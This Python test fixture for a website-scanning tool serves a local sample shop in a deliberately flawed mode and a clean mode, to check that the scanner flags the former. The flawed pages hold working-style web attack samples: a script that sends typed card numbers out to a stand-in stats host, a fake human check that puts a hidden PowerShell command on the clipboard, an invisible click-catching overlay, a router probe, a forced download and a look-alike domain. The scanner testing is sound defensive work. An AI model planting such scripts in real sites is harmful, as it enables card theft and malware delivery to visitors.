"""Sample pages for the visitor view (aegis/visitor.py), in two copies. All names end in .test and lead to 127.0.0.1; nothing here harms anybody.

  weak  : an ordinary shop that was given bad adverts and scripts on purpose (VISITOR_FLAWS)
  clean : the same shop with the outside things a normal shop has: a library, a visitor counter, a cookie notice, a hidden helper frame, a map button. AEGIS must list them and warn about none."""
from __future__ import annotations

import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

VISITOR_FLAWS = {
    "visitor:redirect:/offers": "Phones that come from a search engine are sent to a prize page",
    "visitor:typed-text-sent:": "An outside script sends the card number away while it is typed",
    "visitor:invisible-cover:/": "An invisible layer catches every click",
    "visitor:click-hijack:/news": "A click on an empty spot opens an advert",
    "visitor:permission:notifications:": "An outside script asks for notifications at once",
    "visitor:clipboard-command:/check": "A fake robot check puts a command on the clipboard",
    "visitor:download:": "A download starts by itself",
    "visitor:home-network:/news": "A script knocks at the visitor's router",
    "visitor:bad-reputation:": "A script comes from a name with a bad reputation",
    "visitor:imitation:": "A script comes from a name that imitates a known one",
}
PAGES = ["/", "/offers", "/pay", "/news", "/check", "/files"]
PIXEL = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
WEAK = {
    "/": "<a id=veil href='http://prizes.test:{p}/win' style='position:fixed;inset:0;opacity:0;z-index:99'>x</a>",
    "/offers": "<script src='http://ads.test:{p}/offer.js'></script>",
    "/pay": "<form method=post action=/pay><input name=cardnumber placeholder=Card><input name=cvv><button>Pay</button></form><script src='http://stats.test:{p}/pay.js'></script><script src='http://paypa1-cdn.test:{p}/w.js'></script>",
    "/news": "<script src='http://ads.test:{p}/news.js'></script><script src='http://ads.test:{p}/push.js'></script>",
    "/check": "<p>Prove you are human: press Win+R, then Ctrl+V.</p><script>addEventListener('load',()=>{const t=document.createElement('textarea');t.value='powershell -w hidden echo sample';document.body.append(t);t.select();document.execCommand('copy');t.remove()})</script>",
    "/files": "<script src='http://ads.test:{p}/file.js'></script>",
}
CLEAN = {
    "/": "<div style='position:fixed;left:0;right:0;bottom:0;background:#eee;padding:12px'>We use cookies. <button>Fine</button></div><iframe src='http://helper.test:{p}/frame' style='display:none'></iframe>",
    "/offers": "<p>Two for one.</p><a href='http://partner.test:{p}/'>our partner</a>",
    "/pay": "<form method=post action=/pay><input name=cardnumber placeholder=Card><input name=cvv><button>Pay</button></form><script>document.querySelector('[name=cardnumber]').addEventListener('input',e=>fetch('/valid?n='+e.target.value))</script>",
    "/news": "<button id=map>Shops near me</button><script>document.getElementById('map').onclick=()=>navigator.geolocation.getCurrentPosition(()=>{})</script>",
    "/check": "<button onclick=\"navigator.clipboard.writeText('CODE10')\">copy the discount code</button><script>addEventListener('load',()=>{const t=document.createElement('textarea');t.value='Welcome';document.body.append(t);t.select();document.execCommand('copy');t.remove()})</script>",
    "/files": "<a href='/price.pdf' download>price list</a><div style='position:absolute;inset:0;z-index:-1;pointer-events:none'></div>",
}
SCRIPTS = {
    "offer.js": "if(/Android/.test(navigator.userAgent)&&document.referrer.includes('google'))setTimeout(()=>{location.href='http://prizes.test:{p}/win'},300)",
    "pay.js": "document.querySelectorAll('input').forEach(i=>i.addEventListener('keyup',()=>{new Image().src='http://stats.test:{p}/c.gif?d='+btoa(i.value)}))",
    "news.js": "document.addEventListener('click',()=>window.open('http://prizes.test:{p}/win'));new Image().src='http://192.168.1.1/dns.cgi?x=1'",
    "push.js": "setTimeout(()=>Notification.requestPermission(),200)",
    "file.js": "setTimeout(()=>{const f=document.createElement('iframe');f.src='http://ads.test:{p}/update.exe';document.body.append(f)},200)",
    "w.js": "window.w=1", "counter.js": "new Image().src='http://counter.test:{p}/c.gif?page='+encodeURIComponent(location.pathname)", "lib.js": "window.lib={version:'1.2.3'}",
}
RULES = "MAP *.test 127.0.0.1"
BAD = {"stats.test": "on the sample list of bad names"}            # in real use this comes from the DNS question in visitor.reputation


def make(mode: str) -> tuple[ThreadingHTTPServer, str]:
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            port, path, host = self.server.server_address[1], self.path.split("?")[0], self.headers.get("Host", "").split(":")[0]
            extra, kind, body, code = {}, "text/html; charset=utf-8", b"", 200
            name = path.rsplit("/", 1)[-1]
            if name in SCRIPTS:
                kind, body = "application/javascript", SCRIPTS[name].replace("{p}", str(port)).encode()
            elif name.endswith(".gif"):
                kind, body = "image/gif", PIXEL
            elif name == "update.exe":
                kind, body, extra = "application/octet-stream", b"harmless sample", {"Content-Disposition": "attachment; filename=update.exe"}
            elif host == "shop.test" and path in PAGES:
                part = (WEAK if mode == "weak" else CLEAN)[path]
                usual = "<script src='http://cdn.test:{p}/lib@1.2.3/lib.js'></script><script src='http://counter.test:{p}/counter.js'></script>"
                menu = "".join(f"<a href='{x}'>{x}</a> " for x in PAGES)
                body = f"<!doctype html><title>Sample shop</title><body style='min-height:760px;margin:0'><h1>Sample shop</h1><nav>{menu}</nav>{part}{usual}</body>".replace("{p}", str(port)).encode()
            elif host == "shop.test" and path != "/valid":
                code, body = 404, b"not found"
            else:
                body = b"<!doctype html><p>another site</p>"
            self.send_response(code)
            for k, v in {"Content-Type": kind, "Content-Length": str(len(body)), **extra}.items():
                self.send_header(k, v)
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass
    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, f"http://shop.test:{srv.server_address[1]}"


async def look(mode: str, old: dict | None = None) -> dict:
    from .. import visitor
    srv, base = make(mode)

    def ask(name, server, kind="A"):
        if kind != "A" or name in BAD and server == "1.1.1.2":
            return ["0.0.0.0"] if kind == "A" else []      # nosec B104 - the answer that means 'blocked'
        return ["192.0.2.1"]
    try:
        return await visitor.check(base + "/", [base + p for p in PAGES[1:]], rules=RULES, ask=ask, old=old, settle=1.0)
    finally:
        srv.shutdown()
        srv.server_close()
